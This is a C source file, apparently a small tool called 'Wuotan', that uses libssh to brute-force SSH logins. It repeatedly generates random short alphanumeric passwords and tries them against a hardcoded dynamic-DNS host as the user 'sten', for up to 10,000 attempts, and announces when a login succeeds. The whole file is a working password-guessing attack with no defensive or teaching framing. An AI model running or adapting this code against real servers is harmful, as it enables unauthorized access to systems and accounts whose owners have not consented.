#include <stdio.h>
#include <time.h>
#include <stdlib.h>
#include <libssh/libssh.h>

#define SIMPLE_CHARSET_LENGTH 36
static const char simple_charset[] = {'a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'i', 'j', 'k', 'l', 'm', 'n', 'o', 'p', 'q', 'r', 's', 't', 'u', 'v', 'w', 'x', 'y', 'z', '0', '1', '2', '3', '4', '5', '6', '7', '8', '9'};

int generate_password(char **password, int *password_length) {
    int random_length = rand() % 16 + 4;
    //printf("Generated length: %d\n", random_length);

    *password = malloc(sizeof(char) * random_length + 1);
    *password_length = random_length;

    for (int i = 0; i < random_length; i++) {
        char c = simple_charset[rand() % SIMPLE_CHARSET_LENGTH];
        //printf("char choosen: %c\n", c);
        (*password)[i] = c;
    }
    (*password)[random_length] = '\0';
}

int try_password(char *username, char *password) {
    fprintf(stdout, "Trying user: %s, password: %s\n", username, password);
    ssh_session my_ssh_session = ssh_new();
    int rc;

    if (my_ssh_session == NULL) {
        return 0;
    }
    ssh_options_set(my_ssh_session, SSH_OPTIONS_HOST, "elizast.ddns.net");
 
    rc = ssh_connect(my_ssh_session);
    if (rc != SSH_OK) {
        fprintf(stderr, "Error connecting to localhost: %s\n", ssh_get_error(my_ssh_session));
        sleep(60);
        return 0;
    }

    rc = ssh_userauth_password(my_ssh_session, username, password);
    if (rc != SSH_AUTH_SUCCESS) {
        fprintf(stderr, "Error authenticating with password: %s\n", ssh_get_error(my_ssh_session));
        ssh_disconnect(my_ssh_session);
        ssh_free(my_ssh_session);
        return 0;
    }
    else {
        fprintf(stdout, "Login worked!\n");
        ssh_disconnect(my_ssh_session);
        ssh_free(my_ssh_session);
        return 1;
    }

    
}

void* crack(void *arg) {
    printf("Starting Wuotan...\n");
    srand(time(NULL));
    for (int try = 0; try < 10000; try++) {
        char *password;
        int password_length;
        generate_password(&password, &password_length);
        if(try_password("sten", password)) {
            break;
        }
        free(password);
    }

    return NULL;
}